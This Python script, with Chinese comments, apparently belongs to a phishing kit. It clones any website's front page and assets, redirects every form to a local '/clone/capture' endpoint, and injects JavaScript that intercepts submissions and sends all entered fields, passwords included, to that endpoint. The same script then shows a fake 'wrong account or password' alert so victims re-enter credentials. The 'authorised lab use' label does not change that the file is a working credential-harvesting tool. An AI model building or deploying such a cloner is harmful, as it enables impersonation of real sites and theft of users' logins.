#!/usr/bin/env python3
"""
静态前端克隆器（授权实验用）。

输入域名/URL，抓取首页及静态资源（CSS/图片/字体/JS），保存到：
  clones/<domain-slug>/<timestamp>/
    index.html
    assets/...
    meta.json

默认移除原始 JavaScript，并注入表单捕获脚本；可通过 keep_scripts 保留原始 JS
（不推荐，可能引入外部请求或与捕获脚本冲突）。

限制：
- 最多 MAX_ASSETS 个资源、MAX_TOTAL_BYTES 总字节、MAX_ASSET_BYTES 单资源
- 默认拒绝解析到内网/回环地址的主机；如需克隆内网站点，设置环境变量
  CLONE_ALLOW_PRIVATE=1
- 仅用于授权的隔离实验环境
"""
import datetime
import hashlib
import ipaddress
import json
import mimetypes
import os
import posixpath
import re
import shutil
import socket
import sys
from urllib.parse import unquote, urljoin, urlparse

import requests
from bs4 import BeautifulSoup

import clone_store

MAX_ASSETS = 160
MAX_TOTAL_BYTES = 60 * 1024 * 1024
MAX_ASSET_BYTES = 10 * 1024 * 1024
TIMEOUT = 15
UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36 Edg/158.0.0.0"
)

CAPTURE_JS = """
(function () {
  if (window.__cloneCaptureInstalled) return;
  window.__cloneCaptureInstalled = true;
  function showError() {
    try { alert("账号或密码错误，请重试"); } catch (e) {}
  }
  function collect(form) {
    var data = {};
    try {
      new FormData(form).forEach(function (value, key) {
        if (typeof value === "string") data[key] = value;
      });
    } catch (e) {}
    return data;
  }
  document.addEventListener("submit", function (event) {
    event.preventDefault();
    event.stopImmediatePropagation();
    var form = event.target;
    var payload = { fields: collect(form), page: location.href };
    fetch("/clone/capture", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload)
    }).catch(function () {}).finally(showError);
  }, true);
})();
"""


class CloneError(Exception):
    pass


def _log(progress, message):
    if not progress:
        return
    try:
        progress(message)
    except Exception:
        pass


def normalize_url(raw):
    raw = (raw or "").strip()
    if not raw:
        raise CloneError("请输入域名或 URL")
    if "://" not in raw:
        raw = "https://" + raw
    parsed = urlparse(raw)
    if parsed.scheme not in ("http", "https") or not parsed.hostname:
        raise CloneError("只支持 http/https URL")
    return parsed.geturl()


def _host_allowed(host, cache):
    if not host:
        return False
    if os.environ.get("CLONE_ALLOW_PRIVATE") == "1":
        return True
    if host in cache:
        return cache[host]
    ok = True
    try:
        infos = socket.getaddrinfo(host, None)
    except socket.gaierror:
        ok = False
    else:
        for info in infos:
            try:
                ip = ipaddress.ip_address(info[4][0])
            except ValueError:
                continue
            if (
                ip.is_private
                or ip.is_loopback
                or ip.is_link_local
                or ip.is_reserved
                or ip.is_multicast
                or ip.is_unspecified
            ):
                ok = False
                break
    cache[host] = ok
    return ok


def _read_limited(resp, limit):
    chunks = []
    total = 0
    for chunk in resp.iter_content(16384):
        if not chunk:
            continue
        total += len(chunk)
        if total > limit:
            raise CloneError(f"资源超过 {limit} 字节限制")
        chunks.append(chunk)
    return b"".join(chunks), total


def _ext_for(url, content_type, kind=None):
    path_ext = os.path.splitext(unquote(urlparse(url).path))[1].lower()
    if path_ext and len(path_ext) <= 8:
        ext = path_ext
    else:
        ext = mimetypes.guess_extension((content_type or "").split(";")[0].strip()) or ".bin"
    if kind == "css" and not ext.endswith(".css"):
        ext = ".css"
    if kind == "js" and not ext.endswith(".js"):
        ext = ".js"
    return ext


def _asset_name(url, content_type, kind=None):
    ext = _ext_for(url, content_type, kind)
    base = os.path.basename(unquote(urlparse(url).path)) or "asset"
    base = re.sub(r"[^A-Za-z0-9._-]", "_", base)[:70] or "asset"
    if not os.path.splitext(base)[1]:
        base += ext
    return f"{hashlib.sha1(url.encode('utf-8')).hexdigest()[:10]}_{base}"


def _rel(local_path, from_local):
    from_dir = posixpath.dirname(from_local) or "."
    return posixpath.relpath(local_path, start=from_dir)


def process_css(css_text, css_url, css_local, fetch_asset, depth=0):
    """处理 CSS 中的 url() / @import，返回本地化后的 CSS 文本。"""
    if depth > 5 or not css_text:
        return css_text

    import_re = re.compile(
        r"@import\s+(?:url\(\s*)?(['\"]?)([^'\")\s;]+)\1\s*\)?([^;]*);", re.I
    )

    def repl_import(match):
        raw = match.group(2).strip()
        if not raw or raw.startswith(("data:", "#")):
            return match.group(0)
        abs_url = urljoin(css_url, raw)
        local = fetch_asset(abs_url, kind="css", referer=css_url, depth=depth + 1)
        if not local:
            return match.group(0)
        media = match.group(3) or ""
        return f'@import url("__CLONE_LOCAL__{_rel(local, css_local)}"){media};'

    css_text = import_re.sub(repl_import, css_text)

    url_re = re.compile(r"url\(\s*(['\"]?)(.*?)\1\s*\)", re.I | re.S)

    def repl_url(match):
        raw = match.group(2).strip()
        if not raw or raw.startswith(
            ("data:", "#", "__CLONE_LOCAL__", "blob:", "about:")
        ):
            return match.group(0)
        abs_url = urljoin(css_url, raw)
        local = fetch_asset(abs_url, referer=css_url, depth=depth + 1)
        if not local:
            return match.group(0)
        return f'url("__CLONE_LOCAL__{_rel(local, css_local)}")'

    css_text = url_re.sub(repl_url, css_text)
    return css_text.replace("__CLONE_LOCAL__", "")


def _rewrite_srcset(value, base_url, fetch_asset):
    if not value or "data:" in value:
        return value
    parts = []
    for item in value.split(","):
        item = item.strip()
        if not item:
            continue
        bits = item.split()
        raw_url = bits[0]
        descriptor = " ".join(bits[1:])
        local = fetch_asset(urljoin(base_url, raw_url))
        parts.append((local or raw_url) + (f" {descriptor}" if descriptor else ""))
    return ", ".join(parts)


def clone_site(raw_url, keep_scripts=False, progress=None, max_assets=MAX_ASSETS):
    url = normalize_url(raw_url)
    host_cache = {}
    host = urlparse(url).hostname
    if not _host_allowed(host, host_cache):
        raise CloneError(
            "目标解析到内网/回环地址，已拒绝。"
            "如确需克隆内网站点，请设置 CLONE_ALLOW_PRIVATE=1"
        )

    session = requests.Session()
    session.headers.update({
        "User-Agent": UA,
        "Accept-Language": "zh-CN,zh;q=0.9,en;q=0.8",
    })

    _log(progress, f"[clone] 抓取首页 {url}")
    resp = None
    try:
        resp = session.get(
            url,
            timeout=TIMEOUT,
            allow_redirects=True,
            stream=True,
            headers={"Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"},
        )
        resp.raise_for_status()
        content_type = (resp.headers.get("Content-Type") or "").split(";")[0].strip().lower()
        final_url = resp.url
        final_host = urlparse(final_url).hostname
        if final_host and final_host != host and not _host_allowed(final_host, host_cache):
            raise CloneError("重定向到内网/回环地址，已拒绝")
        if "html" not in content_type and "xml" not in content_type:
            raise CloneError(f"目标返回的不是 HTML 页面: {content_type or 'unknown'}")
        body, html_size = _read_limited(resp, MAX_ASSET_BYTES)
        header_encoding = None
        charset_match = re.search(
            r"charset=([\w-]+)", resp.headers.get("Content-Type", ""), re.I
        )
        if charset_match:
            header_encoding = charset_match.group(1)
        if header_encoding and header_encoding.lower() in ("iso-8859-1", "latin-1"):
            header_encoding = None
    except requests.RequestException as exc:
        raise CloneError(f"抓取首页失败: {exc}")
    finally:
        if resp is not None:
            resp.close()

    soup = BeautifulSoup(body, "html.parser", from_encoding=header_encoding)
    title = soup.title.get_text(" ", strip=True) if soup.title else ""

    domain = urlparse(final_url).netloc or (urlparse(final_url).hostname or "site")
    slug = clone_store.slugify(domain)
    timestamp = datetime.datetime.now().strftime("%Y%m%d-%H%M%S")
    base_id = f"{slug}_{timestamp}"
    path = f"{slug}/{timestamp}"
    suffix = 0
    while os.path.exists(os.path.join(clone_store.CLONES_DIR, path)):
        suffix += 1
        base_id = f"{slug}_{timestamp}-{suffix}"
        path = f"{slug}/{timestamp}-{suffix}"

    clone_dir = os.path.join(clone_store.CLONES_DIR, path)
    assets_dir = os.path.join(clone_dir, "assets")
    os.makedirs(assets_dir, exist_ok=True)

    cache = {}
    files = 0
    total_bytes = html_size
    count = 0
    truncated = False

    def fetch_asset(abs_url, kind=None, referer=None, depth=0):
        nonlocal files, total_bytes, count, truncated
        if not abs_url:
            return None
        abs_url = abs_url.split("#", 1)[0]
        parsed = urlparse(abs_url)
        if parsed.scheme not in ("http", "https") or not parsed.hostname:
            return None
        if abs_url in cache:
            return cache[abs_url]
        if not _host_allowed(parsed.hostname, host_cache):
            return None
        if count >= max_assets or total_bytes >= MAX_TOTAL_BYTES:
            if not truncated:
                truncated = True
                _log(progress, "[clone] 已达到资源数量/体积上限，后续资源保持原 URL")
            return None

        _log(progress, f"[clone]   + {abs_url}")
        asset_resp = None
        try:
            asset_resp = session.get(
                abs_url,
                timeout=TIMEOUT,
                allow_redirects=True,
                stream=True,
                headers={"Accept": "*/*", "Referer": referer or final_url},
            )
            asset_resp.raise_for_status()
            final_asset_url = asset_resp.url
            final_asset_host = urlparse(final_asset_url).hostname
            if final_asset_host and final_asset_host != parsed.hostname:
                if not _host_allowed(final_asset_host, host_cache):
                    return None
            asset_type = (
                (asset_resp.headers.get("Content-Type") or "")
                .split(";")[0]
                .strip()
                .lower()
            )
            content, size = _read_limited(asset_resp, MAX_ASSET_BYTES)
            is_css = (
                kind == "css"
                or asset_type == "text/css"
                or urlparse(final_asset_url).path.lower().endswith(".css")
            )
            is_js = (
                kind == "js"
                or "javascript" in asset_type
                or urlparse(final_asset_url).path.lower().endswith(".js")
            )
            local_kind = "css" if is_css else ("js" if is_js else None)
            name = _asset_name(final_asset_url, asset_type, local_kind)
            local_rel = f"assets/{name}"
            local_abs = os.path.join(assets_dir, name)

            if is_css:
                encoding = asset_resp.encoding
                if not encoding or encoding.lower() in ("iso-8859-1", "latin-1"):
                    encoding = "utf-8"
                try:
                    text = content.decode(encoding, "replace")
                except LookupError:
                    text = content.decode("utf-8", "replace")
                text = process_css(text, final_asset_url, local_rel, fetch_asset, depth)
                with open(local_abs, "w", encoding="utf-8") as f:
                    f.write(text)
            else:
                with open(local_abs, "wb") as f:
                    f.write(content)

            files += 1
            count += 1
            total_bytes += size
            cache[abs_url] = local_rel
            return local_rel
        except (requests.RequestException, CloneError, OSError) as exc:
            _log(progress, f"[clone]   ! 跳过 {abs_url}: {exc}")
            return None
        finally:
            if asset_resp is not None:
                asset_resp.close()

    # 清理可能干扰本地化的标签
    for base in soup.find_all("base"):
        base.decompose()
    for meta in soup.find_all("meta"):
        if (meta.get("http-equiv") or "").lower() == "refresh":
            meta.decompose()

    if not keep_scripts:
        for tag in soup.find_all("script"):
            tag.decompose()
        for tag in soup.find_all(True):
            for attr in list(tag.attrs):
                if attr.lower().startswith("on"):
                    del tag.attrs[attr]

    try:
        # 内联 style 与 <style> 块
        for tag in soup.find_all(True):
            if tag.get("style"):
                tag["style"] = process_css(
                    tag["style"], final_url, "", fetch_asset, 0
                )
        for style_tag in soup.find_all("style"):
            if style_tag.string:
                style_tag.string = process_css(
                    str(style_tag.string), final_url, "", fetch_asset, 0
                )

        # <link>
        for tag in soup.find_all("link"):
            rel = tag.get("rel") or []
            rel_text = " ".join(rel).lower() if isinstance(rel, list) else str(rel).lower()
            href = tag.get("href")
            if not href:
                continue
            if any(
                key in rel_text
                for key in (
                    "stylesheet", "icon", "preload", "modulepreload", "manifest",
                    "apple-touch-icon",
                )
            ):
                kind = "css" if "stylesheet" in rel_text else None
                local = fetch_asset(urljoin(final_url, href), kind=kind, depth=0)
                if local:
                    tag["href"] = local
                    for attr in ("integrity", "crossorigin"):
                        if tag.has_attr(attr):
                            del tag.attrs[attr]

        # <script src>（仅在 keep_scripts 时保留）
        if keep_scripts:
            for tag in soup.find_all("script"):
                src = tag.get("src")
                if not src:
                    continue
                local = fetch_asset(urljoin(final_url, src), kind="js", depth=0)
                if local:
                    tag["src"] = local
                    for attr in ("integrity", "crossorigin"):
                        if tag.has_attr(attr):
                            del tag.attrs[attr]

        # 图片/媒体/嵌入资源
        for tag in soup.find_all(["img", "source"]):
            for attr in ("src", "data-src", "data-original"):
                if tag.get(attr):
                    local = fetch_asset(urljoin(final_url, tag[attr]))
                    if local:
                        tag[attr] = local
            if tag.get("srcset"):
                tag["srcset"] = _rewrite_srcset(tag["srcset"], final_url, fetch_asset)

        for tag in soup.find_all(["video", "audio"]):
            for attr in ("src", "poster"):
                if tag.get(attr):
                    local = fetch_asset(urljoin(final_url, tag[attr]))
                    if local:
                        tag[attr] = local

        for tag in soup.find_all("input"):
            if (tag.get("type") or "").lower() == "image" and tag.get("src"):
                local = fetch_asset(urljoin(final_url, tag["src"]))
                if local:
                    tag["src"] = local

        for tag in soup.find_all("object"):
            if tag.get("data"):
                local = fetch_asset(urljoin(final_url, tag["data"]))
                if local:
                    tag["data"] = local

        for tag in soup.find_all("embed"):
            if tag.get("src"):
                local = fetch_asset(urljoin(final_url, tag["src"]))
                if local:
                    tag["src"] = local

        for tag in soup.find_all("image"):
            for attr in ("href", "{http://www.w3.org/1999/xlink}href"):
                if tag.get(attr):
                    local = fetch_asset(urljoin(final_url, tag[attr]))
                    if local:
                        tag[attr] = local

        # 链接全部留在当前页，避免跳到真实站点
        for tag in soup.find_all(["a", "area"]):
            href = tag.get("href")
            if href and not href.startswith(("#", "mailto:", "tel:")):
                tag["href"] = "#"

        # 表单统一提交到克隆捕获接口
        for form in soup.find_all("form"):
            form["action"] = "/clone/capture"
            form["method"] = "post"
            form["target"] = "_self"

        # 统一 UTF-8
        if soup.head is None:
            head = soup.new_tag("head")
            if soup.html is not None:
                soup.html.insert(0, head)
            else:
                soup.insert(0, head)
        charset_found = False
        for meta in soup.head.find_all("meta"):
            if meta.get("charset"):
                meta["charset"] = "utf-8"
                charset_found = True
            elif (meta.get("http-equiv") or "").lower() == "content-type":
                meta["content"] = "text/html; charset=utf-8"
                charset_found = True
        if not charset_found:
            meta = soup.new_tag("meta")
            meta["charset"] = "utf-8"
            soup.head.insert(0, meta)

        # 注入捕获脚本
        if soup.body is None:
            body_tag = soup.new_tag("body")
            if soup.html is not None:
                soup.html.append(body_tag)
            else:
                soup.append(body_tag)
        script = soup.new_tag("script")
        script["data-clone-capture"] = "1"
        script.string = CAPTURE_JS
        soup.body.append(script)

        html_out = str(soup)
        if not html_out.lstrip().lower().startswith("<!doctype"):
            html_out = "<!DOCTYPE html>\n" + html_out
        with open(os.path.join(clone_dir, "index.html"), "w", encoding="utf-8") as f:
            f.write(html_out)

        html_bytes = len(html_out.encode("utf-8"))
        meta = {
            "id": base_id,
            "path": path,
            "domain": domain,
            "source_url": url,
            "final_url": final_url,
            "title": title[:200],
            "created": datetime.datetime.now().astimezone().isoformat(timespec="seconds"),
            "keep_scripts": bool(keep_scripts),
            "files": files,
            "bytes": total_bytes + html_bytes,
            "truncated": truncated,
        }
        with open(os.path.join(clone_dir, "meta.json"), "w", encoding="utf-8") as f:
            json.dump(meta, f, ensure_ascii=False, indent=2)

        _log(
            progress,
            f"[clone] 完成：{files} 个资源，共 {meta['bytes']} 字节"
            + ("（达到上限，部分资源未下载）" if truncated else ""),
        )
        return meta
    except Exception:
        shutil.rmtree(clone_dir, ignore_errors=True)
        raise


def main():
    import argparse

    parser = argparse.ArgumentParser(description="静态前端克隆（授权实验用）")
    parser.add_argument("url", help="要克隆的域名或 URL")
    parser.add_argument("--keep-scripts", action="store_true", help="保留原始 JS（不推荐）")
    args = parser.parse_args()

    try:
        meta = clone_site(
            args.url,
            keep_scripts=args.keep_scripts,
            progress=lambda line: print(line, flush=True),
        )
    except Exception as exc:
        print(f"[!] 克隆失败: {exc}", file=sys.stderr)
        raise SystemExit(1)

    print(json.dumps(meta, ensure_ascii=False, indent=2))
    print("\n提示: 可在 Web 控制台“克隆”页启用，或调用 clone_store.set_active_clone()")


if __name__ == "__main__":
    main()
